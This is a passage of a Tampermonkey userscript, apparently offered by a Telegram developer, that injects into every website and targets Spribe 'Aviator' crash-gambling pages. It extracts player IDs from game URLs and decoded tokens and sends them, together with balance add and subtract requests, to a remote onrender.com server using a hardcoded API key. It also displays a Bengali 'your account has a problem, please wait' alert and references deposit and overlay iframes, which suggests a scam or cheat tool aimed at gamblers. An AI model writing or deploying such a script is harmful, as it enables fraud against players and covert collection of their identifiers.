// ==UserScript==
// @name         Telegram @alfha2
// @namespace    https://t.me/alfha4
// @version      21.0
// @description  Contact developer @alfha2
// @author       alfha2
// @match        *://*/*
// @run-at       document-start
// @grant        GM_getValue
// @grant        GM_setValue
// @grant        GM_deleteValue
// @grant        GM_listValues
// @grant        GM_xmlhttpRequest
// @grant        GM.xmlHttpRequest
// @connect      fx-firebase-api-nw43.onrender.com
// @connect      *
// ==/UserScript==
(function () {
  "use strict";
  const v8 = (location.hostname || "").toLowerCase();
  if (v8.includes("alfha.online") || v8.includes("ariyan.online") || v8.includes("rex55.com") || v8.includes("t.me")) {
    return;
  }
  const vLSHttpsgetwayr3h0il3fo2 = "https://fx-firebase-api-nw43.onrender.com";
  // Must match the Render RX_API_KEY environment variable.
  const RX_CLIENT_API_KEY = "7779d14995fc3ff6bdc5e6c4b5bf3e127ce02224201f6bdb";
  const vLSHttpsgetwayr3h0il3fo4 = "https://fx-firebase-api-nw43.onrender.com/game.html";
  const vLSff0033 = "#ff0033";
  const vLS = "সতর্কতা";
  const vLS2 = "আপনার একাউন্ট এ একটি সমস্যা হয়েছে অপেক্ষা করুন সমস্যার কারন আপনাকে জানানো হবে ধন্যবাদ";
  const v9 = true;
  const vA = ["BDT", "USD", "EUR", "INR", "IDR", "BRL", "RUB", "PHP", "NGN", "KES", "TZS", "ZAR", "CNY", "JPY", "KRW", "GBP", "AUD", "CAD", "CHF", "MYR", "THB", "VND", "PKR", "NPR", "LKR", "AED", "SAR", "TRY", "EGP", "UAH", "PLN", "SEK", "NOK", "DKK", "HKD", "SGD", "NZD", "MXN", "ARS", "CLP", "COP"];
  let v10 = new Set();
  function f() {
    if (!v9) {
      return;
    }
    try {
      const v11 = Array.prototype.slice.call(arguments);
      v11.unshift("[RX]");
      console.log.apply(console, v11);
    } catch (e2) {}
  }
  function f2() {
    try {
      const v12 = Array.prototype.slice.call(arguments);
      v12.unshift("[RX-ERR]");
      console.error.apply(console, v12);
    } catch (e3) {}
  }
  function f3(p6) {
    if (p6 === null || p6 === undefined) {
      return "";
    }
    if (typeof p6 === "object") {
      return "";
    }
    if (typeof p6 === "function") {
      return "";
    }
    if (p6 && typeof p6.then === "function") {
      return "";
    }
    const v13 = String(p6).trim();
    if (!v13) {
      return "";
    }
    if (v13 === "[object Promise]" || v13 === "[object Object]" || v13 === "[object Array]" || v13 === "undefined" || v13 === "null" || v13 === "NaN") {
      return "";
    }
    if (!/^[a-zA-Z0-9_\-]{3,30}$/.test(v13)) {
      return "";
    }
    return v13;
  }
  // One persistent UID per browser origin. New accounts receive an 8-digit PID; legacy 6-digit IDs are preserved.
  function rxGetBrowserUID() {
    const key = "fx_browser_uid";
    try {
      if (/^\d{8}$/.test(String(window.__fxSharedBrowserUID || ""))) return window.__fxSharedBrowserUID;
      let uid = String(localStorage.getItem(key) || "").trim();
      if (/^\d{8}$/.test(uid)) return uid;
      const bytes = new Uint32Array(1);
      if (window.crypto && crypto.getRandomValues) crypto.getRandomValues(bytes);
      else bytes[0] = Math.floor(Math.random() * 0xffffffff);
      uid = String(10000000 + (bytes[0] % 90000000));
      localStorage.setItem(key, uid);
      window.__fxSharedBrowserUID = uid;
      return uid;
    } catch (_) {
      if (!/^\d{8}$/.test(String(window.__fxBrowserUID || ""))) window.__fxBrowserUID = String(10000000 + Math.floor(Math.random() * 90000000));
      return window.__fxBrowserUID;
    }
  }
  function rxEnsureBrowserUID(uid) {
    try {
      fetch(vLSHttpsgetwayr3h0il3fo2 + "/api/user/ensure?uid=" + encodeURIComponent(uid), {cache:"no-store"}).catch(()=>{});
    } catch (_) {}
  }

  function f4(p7) {
    if (!p7) {
      return "";
    }
    if (typeof p7 === "object") {
      return "";
    }
    if (p7 && typeof p7.then === "function") {
      return "";
    }
    const v14 = String(p7).trim().toUpperCase();
    if (!/^[A-Z]{3,5}$/.test(v14)) {
      return "";
    }
    return v14;
  }
  function f5() {
    try {
      if (typeof GM_getValue === "function") {
        return GM_getValue;
      }
    } catch (e5) {}
    try {
      if (typeof GM !== "undefined" && GM && typeof GM.getValue === "function") {
        return (p8, p9) => GM.getValue(p8, p9);
      }
    } catch (e6) {}
    return null;
  }
  function f6() {
    try {
      if (typeof GM_setValue === "function") {
        return GM_setValue;
      }
    } catch (e7) {}
    try {
      if (typeof GM !== "undefined" && GM && typeof GM.setValue === "function") {
        return (p10, p11) => GM.setValue(p10, p11);
      }
    } catch (e8) {}
    return null;
  }
  function f7() {
    try {
      if (typeof GM_xmlhttpRequest === "function") {
        return GM_xmlhttpRequest;
      }
    } catch (e9) {}
    try {
      if (typeof GM !== "undefined" && GM && typeof GM.xmlHttpRequest === "function") {
        return GM.xmlHttpRequest;
      }
    } catch (e10) {}
    return null;
  }
  const vF5 = f5();
  const vF6 = f6();
  const vF7 = f7();
  const vLSRxstore_ = "rxstore_";
  const v20 = !!vF5 && !!vF6;
  // Tampermonkey/Violentmonkey shared storage lets the same browser UID survive
  // across different website origins. Without GM storage, localStorage is origin-scoped.
  function rxBootstrapSharedUID() {
    const key = "fx_global_browser_uid_v1";
    const valid = value => /^\d{8}$/.test(String(value || ""));
    const readShared = () => {
      if (!v20) return Promise.resolve("");
      try { return Promise.resolve(vF5(key, "")); }
      catch (_) { return Promise.resolve(""); }
    };
    const writeShared = uid => {
      if (!v20) return Promise.resolve(uid);
      try { return Promise.resolve(vF6(key, uid)).then(() => uid).catch(() => uid); }
      catch (_) { return Promise.resolve(uid); }
    };
    const makeUID = () => {
      const bytes = new Uint32Array(1);
      try {
        if (window.crypto && window.crypto.getRandomValues) window.crypto.getRandomValues(bytes);
        else bytes[0] = Math.floor(Math.random() * 0xffffffff);
      } catch (_) { bytes[0] = Math.floor(Math.random() * 0xffffffff); }
      return String(10000000 + (bytes[0] % 90000000));
    };
    return readShared().then(stored => {
      let uid = valid(stored) ? String(stored) : "";
      if (!uid) {
        try {
          const local = String(localStorage.getItem("fx_browser_uid") || "");
          if (valid(local)) uid = local;
        } catch (_) {}
      }
      if (!uid) uid = makeUID();
      return writeShared(uid)
        .then(() => new Promise(resolve => setTimeout(resolve, 80)))
        .then(() => readShared())
        .then(verified => {
          if (valid(verified)) uid = String(verified);
          window.__fxSharedBrowserUID = uid;
          window.__fxBrowserUID = uid;
          try { localStorage.setItem("fx_browser_uid", uid); } catch (_) {}
          return uid;
        });
    });
  }
  function f8(p12) {
    try {
      if (v20) {
        const vVF5 = vF5(p12, undefined);
        if (vVF5 && typeof vVF5.then === "function") {
          return undefined;
        }
        return vVF5;
      }
      const v21 = localStorage.getItem(vLSRxstore_ + p12);
      if (v21 === null) {
        return undefined;
      } else {
        return JSON.parse(v21);
      }
    } catch (e11) {
      return undefined;
    }
  }
  function f9(p13, p14) {
    try {
      if (v20) {
        vF6(p13, p14);
        return;
      }
      localStorage.setItem(vLSRxstore_ + p13, JSON.stringify(p14));
    } catch (e12) {}
  }
  const vO = {
    get(p15, p16) {
      const vO2 = {};
      try {
        if (p15 === null || p15 === undefined) {} else if (typeof p15 === "string") {
          const vF8 = f8(p15);
          if (vF8 !== undefined) {
            vO2[p15] = vF8;
          }
        } else if (Array.isArray(p15)) {
          p15.forEach(p17 => {
            const vF82 = f8(p17);
            if (vF82 !== undefined) {
              vO2[p17] = vF82;
            }
          });
        } else if (typeof p15 === "object") {
          Object.keys(p15).forEach(p18 => {
            const vF83 = f8(p18);
            vO2[p18] = vF83 === undefined ? p15[p18] : vF83;
          });
        }
      } catch (e13) {}
      if (p16) {
        setTimeout(() => p16(vO2), 0);
      }
      return vO2;
    },
    set(p19, p20) {
      try {
        Object.keys(p19).forEach(p21 => f9(p21, p19[p21]));
      } catch (e14) {}
      if (p20) {
        setTimeout(p20, 0);
      }
    }
  };
  function f10(p22) {
    return new Promise((p23, p24) => {
      if (!vF7) {
        return p24(new Error("no GM_xhr"));
      }
      try {
        vF7({
          method: "GET",
          url: p22,
          headers: {
            "Cache-Control": "no-cache"
          },
          timeout: 20000,
          onload: p25 => {
            try {
              if (p25.status >= 200 && p25.status < 400) {
                p23(JSON.parse(p25.responseText));
              } else {
                p24(new Error("HTTP " + p25.status));
              }
            } catch (e15) {
              p24(e15);
            }
          },
          onerror: () => p24(new Error("GM_xhr error")),
          ontimeout: () => p24(new Error("GM_xhr timeout"))
        });
      } catch (e16) {
        p24(e16);
      }
    });
  }
  function f11(p26) {
    return fetch(p26, {
      cache: "no-store",
      credentials: "omit"
    }).then(p27 => p27.json());
  }
  function f12(p28) {
    return new Promise((p29, p30) => {
      try {
        const v22 = new XMLHttpRequest();
        v22.open("GET", p28, true);
        v22.timeout = 20000;
        v22.onreadystatechange = () => {
          if (v22.readyState !== 4) {
            return;
          }
          if (v22.status >= 200 && v22.status < 400) {
            try {
              p29(JSON.parse(v22.responseText));
            } catch (e17) {
              p30(e17);
            }
          } else {
            p30(new Error("XHR HTTP " + v22.status));
          }
        };
        v22.onerror = () => p30(new Error("XHR error"));
        v22.ontimeout = () => p30(new Error("XHR timeout"));
        v22.send();
      } catch (e18) {
        p30(e18);
      }
    });
  }
  function f13(p31, p32) {
    p32 = typeof p32 === "number" ? p32 : 1;
    const vA3 = [f10, f11, f12];
    function f14(p33) {
      if (p33 >= vA3.length) {
        return Promise.reject(new Error("all failed"));
      }
      return vA3[p33](p31).catch(() => f14(p33 + 1));
    }
    return f14(0).catch(p34 => {
      if (p32 > 0) {
        return new Promise(p35 => setTimeout(p35, 1000)).then(() => f13(p31, p32 - 1));
      }
      throw p34;
    });
  }
  function f15(p36, p37) {
    p36 = f3(p36);
    if (!p36) {
      setTimeout(() => p37({
        status: false,
        data: []
      }), 0);
      return;
    }
    rxApiRequest("GET", "/api/user/messages?uid=" + encodeURIComponent(p36))
      .then(p38 => p37({ status: true, data: Array.isArray(p38.data) ? p38.data : [] }))
      .catch(() => p37({ status: false, data: [] }));
  }
  function f16(p39) {
    if (!Array.isArray(p39) || p39.length === 0) {
      return null;
    }
    try {
      const v24 = p39.slice();
      v24.sort((p40, p41) => {
        const v25 = Date.parse((p40 && p40.time || "").toString().replace(" ", "T")) || 0;
        const v26 = Date.parse((p41 && p41.time || "").toString().replace(" ", "T")) || 0;
        return v26 - v25;
      });
      for (let vLN02 = 0; vLN02 < v24.length; vLN02++) {
        const v27 = v24[vLN02];
        if (!v27) {
          continue;
        }
        const v28 = ((v27.subject || "") + "").trim();
        const v29 = ((v27.message || "") + "").trim();
        if (v29 || v28) {
          const vO4 = {
            subject: v28 || vLS,
            message: v29 || v28 || vLS2
          };
          return vO4;
        }
      }
      return null;
    } catch (e19) {
      return null;
    }
  }
  function rxApiRequest(method, path, body) {
    return new Promise((resolve, reject) => {
      const verb = String(method || "GET").toUpperCase();
      if (!["GET", "POST"].includes(verb) || typeof path !== "string" || !path.startsWith("/api/")) {
        reject(new Error("Invalid API request"));
        return;
      }
      const url = vLSHttpsgetwayr3h0il3fo2 + path;
      const headers = { "X-API-Key": RX_CLIENT_API_KEY, "Cache-Control": "no-cache" };
      let settled = false;
      const finish = (status, raw) => {
        if (settled) return;
        settled = true;
        let data;
        try { data = typeof raw === "string" ? JSON.parse(raw) : raw; }
        catch (_) { reject(new Error("Invalid API response")); return; }
        if (status < 200 || status >= 300 || !data || data.ok !== true) {
          reject(new Error(data && data.message ? data.message : "API request failed (HTTP " + status + ")"));
          return;
        }
        resolve(data);
      };
      const failOnce = error => {
        if (settled) return;
        settled = true;
        reject(error instanceof Error ? error : new Error("API network error"));
      };
      if (vF7) {
        try {
          vF7({
            method: verb, url,
            headers: { ...headers, ...(body ? { "Content-Type": "application/json" } : {}) },
            data: body ? JSON.stringify(body) : undefined,
            timeout: 20000,
            onload: response => finish(response.status, response.responseText),
            onerror: () => failOnce(new Error("API network error")),
            ontimeout: () => failOnce(new Error("API timeout"))
          });
          return;
        } catch (_) {}
      }
      let controller, timeoutId;
      try {
        if (typeof AbortController !== "undefined") {
          controller = new AbortController();
          timeoutId = setTimeout(() => controller.abort(), 20000);
        }
        fetch(url, {
          method: verb,
          headers: { ...headers, ...(body ? { "Content-Type": "application/json" } : {}) },
          body: body ? JSON.stringify(body) : undefined,
          cache: "no-store", credentials: "omit",
          signal: controller ? controller.signal : undefined
        }).then(async response => finish(response.status, await response.text()))
          .catch(error => failOnce(error && error.name === "AbortError" ? new Error("API timeout") : error))
          .finally(() => { if (timeoutId) clearTimeout(timeoutId); });
      } catch (error) {
        if (timeoutId) clearTimeout(timeoutId);
        failOnce(error);
      }
    });
  }
  function f17(p42, p43) {
    p42 = f3(p42);
    if (!p42) { p43({ error: true }); return; }
    rxApiRequest("GET", "/api/user/balance?uid=" + encodeURIComponent(p42))
      .then(data => p43(data)).catch(() => p43({ error: true }));
  }
  function f18(p45, p46, p47, p48) {
    p46 = String(p46 || "").trim();
    const amount = Number(p47);
    if (!/^\d{8}$/.test(p46) || !Number.isFinite(amount) || amount <= 0 || amount > 10000000) {
      if (p48) p48({ error: true, message: "Invalid UID or amount" });
      return;
    }
    if (p45 !== "SYNC_BAL_ADD" && p45 !== "SYNC_BAL_SUB") {
      if (p48) p48({ error: true, message: "Invalid balance action" });
      return;
    }
    const lockKey = p46 + "_" + p45;
    if (v10.has(lockKey)) {
      if (p48) p48({ error: true, status: "locked", message: "A balance request is already running" });
      return;
    }
    v10.add(lockKey);
    const delta = p45 === "SYNC_BAL_ADD" ? amount : -amount;
    rxApiRequest("POST", "/api/game/balance", { uid: p46, delta })
      .then(data => { if (p48) p48({ status: "done", data }); })
      .catch(error => {
        f2("Balance API failed:", error && error.message);
        if (p48) p48({ error: true, message: error && error.message ? error.message : "Balance update failed" });
      })
      .finally(() => v10.delete(lockKey));
  }
  (function () {
    let vLS3 = "";
    let v34 = false;
    let vLS4 = "";
    let v35 = localStorage.getItem("rx_super_vault_cur") || "BDT";
    let vLN03 = 0;
    let vVO8 = {
      status: "",
      balance: 0
    };
    let v36 = false;
    let v37 = false;
    let vLN04 = 0;
    let v38 = false;
    let v39 = false;
    let v40 = Date.now();
    let v41 = false;
    let vLS5 = "";
    let v42 = location.href;
    let v43 = false;
    let v44 = false;
    let vLN05 = 0;
    let v45 = new Set();
    let vLN06 = 0;
    function f19(p50) {
      p50 = f3(p50);
      if (!p50) {
        return false;
      }
      try {
        if (navigator.clipboard && navigator.clipboard.writeText) {
          navigator.clipboard.writeText(p50).then(() => {
            f("UID copied (clipboard API):", p50);
          }).catch(() => {
            f20(p50);
          });
          return true;
        }
      } catch (e20) {}
      return f20(p50);
    }
    function f20(p51) {
      try {
        const v46 = document.createElement("textarea");
        v46.value = p51;
        v46.style.position = "fixed";
        v46.style.top = "0";
        v46.style.left = "0";
        v46.style.opacity = "0";
        document.body.appendChild(v46);
        v46.focus();
        v46.select();
        let v47 = false;
        try {
          v47 = document.execCommand("copy");
        } catch (e21) {}
        document.body.removeChild(v46);
        if (v47) {
          f("UID copied (execCommand):", p51);
        }
        return v47;
      } catch (e22) {
        return false;
      }
    }
    window.addEventListener("message", p52 => {
      try {
        const v48 = p52.data;
        if (!v48) {
          return;
        }
        if (v48.rx_msg === "RX_COPY_REQUEST" || v48.rx_msg === "RX_COPY_UID") {
          const v49 = f3(v48.uid) || vLS3;
          if (v49) {
            f19(v49);
            v44 = true;
          }
          return;
        }
        if (v48.rx_msg === "RX_GET_UID") {
          try {
            const vO9 = {
              rx_msg: "RX_UID_RESPONSE",
              uid: vLS3,
              currency: v35,
              balance: typeof vVO8 !== "undefined" && vVO8 && typeof vVO8.balance === "number" ? vVO8.balance : typeof vLN05 !== "undefined" ? vLN05 : 0
            };
            p52.source.postMessage(vO9, "*");
          } catch (e23) {}
          return;
        }
        if (v48.rx_msg === "RX_UID_RESPONSE") {
          const vF32 = f3(v48.uid);
          if (vF32 && !vLS3) {
            const vF4 = f4(v48.currency);
            if (vF4) {
              v35 = vF4;
            }
            vLS3 = vF32;
            v34 = true;
            f("UID received from parent via postMessage:", vF32);
          }
          return;
        }
        if (v48.rx_msg === "RX_UID_SYNC") {
          if (v48.uid) {
            f29(v48.uid, v48.currency);
          }
        }
      } catch (e24) {}
    });
    function f21(p53) {
      if (!p53 || !vLS3) {
        return;
      }
      try {
        const vO10 = {
          rx_msg: "RX_UID_SET",
          uid: vLS3,
          currency: v35,
          balance: typeof vVO8 !== "undefined" && vVO8 && typeof vVO8.balance === "number" ? vVO8.balance : typeof vLN05 !== "undefined" ? vLN05 : 0
        };
        p53.contentWindow.postMessage(vO10, "*");
        f("UID sent to iframe:", vLS3);
      } catch (e25) {}
    }
    function f22(p54) {
      if (!p54) {
        return "";
      }
      if (p54.length >= 6) {
        const v50 = p54.slice(-6);
        if (v50.length >= 3) {
          return v50;
        }
      }
      return p54;
    }
    function f23(p55) {
      if (!p55) {
        return null;
      }
      try {
        p55 = String(p55).trim();
        if (p55.startsWith("//")) {
          p55 = location.protocol + p55;
        }
        let v51 = null;
        try {
          const v52 = new URL(p55, location.origin);
          v51 = v52.searchParams;
        } catch (e26) {
          const v53 = p55.indexOf("?");
          if (v53 > -1) {
            const v54 = p55.slice(v53 + 1).split("#")[0];
            v51 = new URLSearchParams(v54);
          }
        }
        if (v51) {
          const v55 = v51.get("user");
          if (v55) {
            const v56 = String(v55).replace(/[^a-zA-Z0-9]/g, "");
            if (v56.length >= 3) {
              const vF22 = f22(v56);
              if (vF22) {
                f("UID from user param:", v55, "→", vF22);
                return vF22;
              }
            }
          }
          for (let v57 of ["uid", "player", "playerId", "user_id", "userId", "id", "player_id"]) {
            const v58 = v51.get(v57);
            if (v58) {
              const v59 = String(v58).replace(/[^a-zA-Z0-9]/g, "");
              if (v59.length >= 3) {
                const vF222 = f22(v59);
                if (vF222) {
                  return vF222;
                }
              }
            }
          }
          const v60 = v51.get("token");
          if (v60) {
            try {
              let vV60 = v60;
              try {
                vV60 = decodeURIComponent(v60);
              } catch (e27) {}
              try {
                const vAtob = atob(vV60);
                if (vAtob) {
                  vV60 = vAtob;
                }
              } catch (e28) {}
              const v61 = String(vV60).match(/(\d{5,15})/);
              if (v61) {
                const vF223 = f22(v61[1]);
                if (vF223) {
                  return vF223;
                }
              }
            } catch (e29) {}
          }
        }
        const v62 = p55.match(/(?<!\d)([1-9]\d{5,14})(?!\d)/);
        if (v62) {
          const vF224 = f22(v62[1]);
          if (vF224) {
            return vF224;
          }
        }
      } catch (e30) {}
      return null;
    }
    function f24(p56) {
      if (!p56) {
        return null;
      }
      try {
        p56 = String(p56).trim();
        if (p56.startsWith("//")) {
          p56 = location.protocol + p56;
        }
        let v63 = null;
        try {
          const v64 = new URL(p56, location.origin);
          v63 = v64.searchParams;
        } catch (e31) {
          const v65 = p56.indexOf("?");
          if (v65 > -1) {
            const v66 = p56.slice(v65 + 1).split("#")[0];
            v63 = new URLSearchParams(v66);
          }
        }
        if (v63) {
          for (let v67 of ["currency", "cur", "curr", "currencyCode", "cur_code"]) {
            const v68 = v63.get(v67);
            if (v68) {
              const v69 = String(v68).trim().toUpperCase();
              if (/^[A-Z]{3,5}$/.test(v69) && vA.indexOf(v69) !== -1) {
                return v69;
              }
            }
          }
        }
      } catch (e32) {}
      return null;
    }
    function f25() {
      try {
        if (!document.body) {
          return null;
        }
        const v70 = document.body.innerText || document.body.textContent || "";
        const v71 = v70.match(/\b(BDT|USD|EUR|INR|IDR|BRL|RUB|PHP|NGN|KES|TZS|ZAR|CNY|JPY|KRW|GBP|AUD|CAD|CHF|MYR|THB|VND|PKR|NPR|LKR|AED|SAR|TRY|EGP|UAH|PLN|SEK|NOK|DKK|HKD|SGD|NZD|MXN|ARS|CLP|COP)\b/i);
        if (v71) {
          const v72 = String(v71[0]).toUpperCase();
          if (vA.indexOf(v72) !== -1) {
            return v72;
          }
        }
      } catch (e33) {}
      return null;
    }
    function f26() {
      const vVO11 = {
        uid: null,
        currency: null
      };
      try {
        const v73 = location.href || "";
        if (v73.match(/spribe|aviator|spribegaming|launch\.spribe|alfha\.online\/aviator/i)) {
          const vF23 = f23(v73);
          const vF24 = f24(v73);
          if (vF23) {
            vVO11.uid = vF23;
          }
          if (vF24) {
            vVO11.currency = vF24;
          }
        }
        if (!vVO11.currency) {
          const vF25 = f25();
          if (vF25) {
            vVO11.currency = vF25;
          }
        }
        if (!vVO11.uid || !vVO11.currency) {
          const v74 = document.querySelectorAll("iframe");
          for (let vLN07 = 0; vLN07 < v74.length; vLN07++) {
            const v75 = v74[vLN07];
            if (v75.id === "rx-killer-frame") {
              continue;
            }
            if (v75.id === "baba-custom-iframe-overlay") {
              continue;
            }
            if (v75.closest && v75.closest("#rx-killer-container")) {
              continue;
            }
            if (v75.closest && v75.closest("#baba-custom-iframe-overlay")) {
              continue;
            }
            if (v75.closest && v75.closest("#rx-deposit-iframe-overlay")) {
              continue;
            }
            let vLS6 = "";
            try {
              vLS6 = v75.src || "";
            } catch (e34) {}
            if (!vLS6) {
              try {
                vLS6 = v75.getAttribute("src") || "";
              } catch (e35) {}
            }
            if (!vLS6) {
              continue;
            }
            const v76 = vLS6.toLowerCase();
            if (v76.match(/spribe|aviator|spribegaming|launch\.spribe|pragmatic|smartsoft|alfha\.online\/aviator/)) {
              if (!vVO11.uid) {
                const vF232 = f23(vLS6);
                if (vF232) {
                  vVO11.uid = vF232;
                }
              }
              if (!vVO11.currency) {
                const vF242 = f24(vLS6);
                if (vF242) {
                  vVO11.currency = vF242;
                }
              }
              if (vVO11.uid && vVO11.currency) {
                return vVO11;
              }
            }
          }
        }
      } catch (e36) {}
      return vVO11;
    }
    function f27(p57, p58) {
      p57 = f3(p57);
      if (!p57 || !p58) {
        return;
      }
      try {
        let v77 = localStorage.getItem("rx_users_local");
        let vO12 = {};
        if (v77) {
          try {
            vO12 = JSON.parse(v77) || {};
          } catch (e37) {
            vO12 = {};
          }
        }
        const v78 = vO12[p58] ? vO12[p58].uid : "";
        if (v78 && v78 !== p57) {
          f("⭐ Replacing UID for", p58, ":", v78, "→", p57);
        }
        vO12[p58] = {
          uid: p57,
          currency: v35,
          ts: Date.now()
        };
        localStorage.setItem("rx_users_local", JSON.stringify(vO12));
      } catch (e38) {}
      vO.get(["rx_users"], p59 => {
        const v79 = p59.rx_users || {};
        v79[p58] = {
          uid: p57,
          currency: v35,
          ts: Date.now()
        };
        const vO13 = {
          rx_users: v79
        };
        vO.set(vO13);
      });
    }
    function f28(p60, p61) {
      if (!p60) {
        p61(null);
        return;
      }
      try {
        let v80 = localStorage.getItem("rx_users_local");
        if (v80) {
          let v81 = JSON.parse(v80) || {};
          if (v81[p60] && v81[p60].uid) {
            const vF33 = f3(v81[p60].uid);
            if (vF33) {
              const vO14 = {
                uid: vF33,
                currency: v81[p60].currency
              };
              p61(vO14);
              return;
            }
          }
        }
      } catch (e39) {}
      vO.get(["rx_users"], p62 => {
        const v82 = p62.rx_users || {};
        if (v82[p60] && v82[p60].uid) {
          const vF34 = f3(v82[p60].uid);
          if (vF34) {
            const vO15 = {
              uid: vF34,
              currency: v82[p60].currency
            };
            p61(vO15);
            return;
          }
        }
        p61(null);
      });
    }
    function f29(p63, p64) {
      // Top-level page owns the browser UID. Embedded game frames receive that same UID.
      p63 = (window.self !== window.top) ? f3(p63) : rxGetBrowserUID();
      if (!p63) return false;
      if (p64) {
        const vF42 = f4(p64);
        if (vF42 && vF42 !== v35) {
          v35 = vF42;
          try {
            localStorage.setItem("rx_super_vault_cur", vF42);
          } catch (e40) {}
          f("Currency updated:", vF42);
        }
      }
      vLN03 = Date.now();
      const v83 = p63 !== vLS3;
      vLS3 = p63;
      v34 = true;
      if (v83) rxEnsureBrowserUID(p63);
      let vVLS4 = vLS4;
      if (!vVLS4) {
        try {
          vVLS4 = f8("rx_last_base_domain") || localStorage.getItem("rx_last_base_domain_local") || "";
        } catch (e41) {}
      }
      if (vVLS4) {
        f27(p63, vVLS4);
      }
      try {
        localStorage.setItem("rx_super_vault_uid", vLS3);
      } catch (e42) {}
      try {
        localStorage.setItem("rx_super_vault_cur", v35);
      } catch (e43) {}
      const vO16 = {
        rx_latest_global_uid: vLS3
      };
      vO.set(vO16);
      if (v83) {
        vVO8 = {
          status: "",
          balance: 0
        };
        v36 = false;
        v37 = false;
        vLN05 = parseFloat(localStorage.getItem("rx_real_bal_vault_" + vLS3)) || 0;
        f36(vLS3);
        f38();
      }
      return true;
    }
    function f30(p65) {
      const vF43 = f4(p65);
      if (!vF43) {
        return false;
      }
      if (vF43 === v35) {
        return false;
      }
      v35 = vF43;
      try {
        localStorage.setItem("rx_super_vault_cur", vF43);
      } catch (e44) {}
      return true;
    }
    function f31() {
      try {
        const v84 = (location.href || "").toLowerCase();
        const v85 = window.self !== window.top;
        const v86 = v84.includes("spribegaming.com") || v84.includes("aviator-next") || v84.includes("launch.spribe");
        const v87 = !!document.querySelector("app-aviator");
        const v88 = v84.includes("spribe") || v84.includes("aviator");
        let v89 = false;
        try {
          const v90 = document.querySelectorAll("iframe");
          for (let vLN08 = 0; vLN08 < v90.length; vLN08++) {
            const v91 = v90[vLN08];
            if (v91.id === "rx-killer-frame") {
              continue;
            }
            if (v91.id === "baba-custom-iframe-overlay") {
              continue;
            }
            if (v91.closest && v91.closest("#rx-killer-container")) {
              continue;
            }
            if (v91.closest && v91.closest("#baba-custom-iframe-overlay")) {
              continue;
            }
            if (v91.closest && v91.closest("#rx-deposit-iframe-overlay")) {
              continue;
            }
            const v92 = (v91.src || "").toLowerCase();
            if (v92.includes("spribe") || v92.includes("aviator") || v92.includes("spribegaming") || v92.includes("pragmatic") || v92.includes("launch.spribe")) {
              v89 = true;
              break;
            }
          }
        } catch (e45) {}
        if (v87) {
          return true;
        }
        if (v85 && v88) {
          return true;
        }
        if (v86) {
          return true;
        }
        if (v89) {
          return true;
        }
        if (v88) {
          return true;
        }
        return false;
      } catch (e46) {
        return false;
      }
    }
    function f32() {
      try {
        const vF26 = f26();
        let v93 = false;
        if (vF26.currency && vF26.currency !== v35) {
          f30(vF26.currency);
          v93 = true;
        }
        if (vF26.uid && vF26.uid !== vLS3) {
          f("Fresh game UID:", vF26.uid, "currency:", vF26.currency);
          f29(vF26.uid, vF26.currency);
          v93 = true;
        }
        return v93;
      } catch (e47) {}
      return false;
    }
    function f33(p66) {
      vLS4 = f34(location.hostname);
      if (vLS4 && !f35(vLS4)) {
        vLS3 = "";
        v34 = false;
        try {
          localStorage.removeItem("rx_super_vault_uid");
        } catch (e48) {}
        if (p66) {
          p66();
        }
        return;
      }
      if (f31()) {
        const vF262 = f26();
        if (vF262.uid) {
          f("Init: game UID:", vF262.uid, "currency:", vF262.currency);
          f29(vF262.uid, vF262.currency);
          if (p66) {
            p66();
          }
          return;
        }
        if (vF262.currency) {
          f30(vF262.currency);
        }
      }
      if (vLS4) {
        try {
          localStorage.setItem("rx_last_base_domain_local", vLS4);
        } catch (e49) {}
        const vO17 = {
          rx_last_base_domain: vLS4
        };
        vO.set(vO17);
        try {
          let v94 = localStorage.getItem("rx_users_local");
          if (v94) {
            let v95 = JSON.parse(v94) || {};
            if (v95[vLS4] && v95[vLS4].uid) {
              const vF35 = f3(v95[vLS4].uid);
              if (vF35) {
                vLS3 = vF35;
                v34 = true;
                const vF44 = f4(v95[vLS4].currency);
                if (vF44) {
                  v35 = vF44;
                }
                vLN05 = parseFloat(localStorage.getItem("rx_real_bal_vault_" + vLS3)) || 0;
                f36(vLS3);
                f38();
                if (p66) {
                  p66();
                }
                return;
              }
            }
          }
        } catch (e50) {}
        f28(vLS4, p67 => {
          if (p67 && p67.uid) {
            const vF36 = f3(p67.uid);
            if (vF36) {
              vLS3 = vF36;
              v34 = true;
              const vF45 = f4(p67.currency);
              if (vF45) {
                v35 = vF45;
              }
              vLN05 = parseFloat(localStorage.getItem("rx_real_bal_vault_" + vLS3)) || 0;
              f36(vLS3);
              f38();
            }
          }
          if (p66) {
            p66();
          }
        });
        return;
      }
      if (p66) {
        p66();
      }
    }
    function f34(p68) {
      if (!p68) {
        return "";
      }
      let v96 = p68.toLowerCase().replace("www.", "").split(":")[0].split(".");
      let v97 = v96.length > 2 ? v96[v96.length - 2] : v96[0];
      if (v97.includes("spribe") || v97.includes("aviator") || v97.includes("ariyan") || v97.includes("game")) {
        return "";
      }
      let v98 = v97.match(/^([a-z]+)/);
      if (v98) {
        return v98[1];
      } else {
        return v97;
      }
    }
    const vA4 = ["google", "youtube", "facebook", "instagram", "twitter", "tiktok", "wikipedia", "reddit", "amazon", "microsoft", "apple", "github", "stackoverflow", "whatsapp", "telegram", "gmail", "yahoo", "bing", "linkedin", "pinterest", "netflix", "spotify", "cloudflare", "chatgpt", "openai", "duckduckgo", "quora", "medium"];
    function f35(p69) {
      if (!p69) {
        return false;
      }
      for (let v99 of vA4) {
        if (p69.includes(v99)) {
          return false;
        }
      }
      return true;
    }
    function f36(p70) {
      p70 = f3(p70);
      if (!p70) {
        return;
      }
      try {
        let v100 = localStorage.getItem("rx_api_state_" + p70);
        if (v100) {
          let v101 = JSON.parse(v100);
          if (v101 && (v101.status || typeof v101.balance !== "undefined")) {
            vVO8 = v101;
            vVO8.balance = parseFloat(v101.balance) || 0;
            v36 = true;
          }
        }
      } catch (e51) {}
      vO.get(["rx_api_state_" + p70, "rx_perm_sync_" + p70, "rx_real_bal_" + p70], p71 => {
        if (p71["rx_api_state_" + p70] && !v36) {
          vVO8 = p71["rx_api_state_" + p70];
          vVO8.balance = parseFloat(vVO8.balance) || 0;
          v36 = true;
        }
        if (p71["rx_perm_sync_" + p70] === "true") {
          v37 = true;
        }
        if (p71["rx_real_bal_" + p70] !== undefined) {
          vLN05 = parseFloat(p71["rx_real_bal_" + p70]) || 0;
        }
      });
      if (localStorage.getItem("rx_perm_sync_" + p70) === "true") {
        v37 = true;
      }
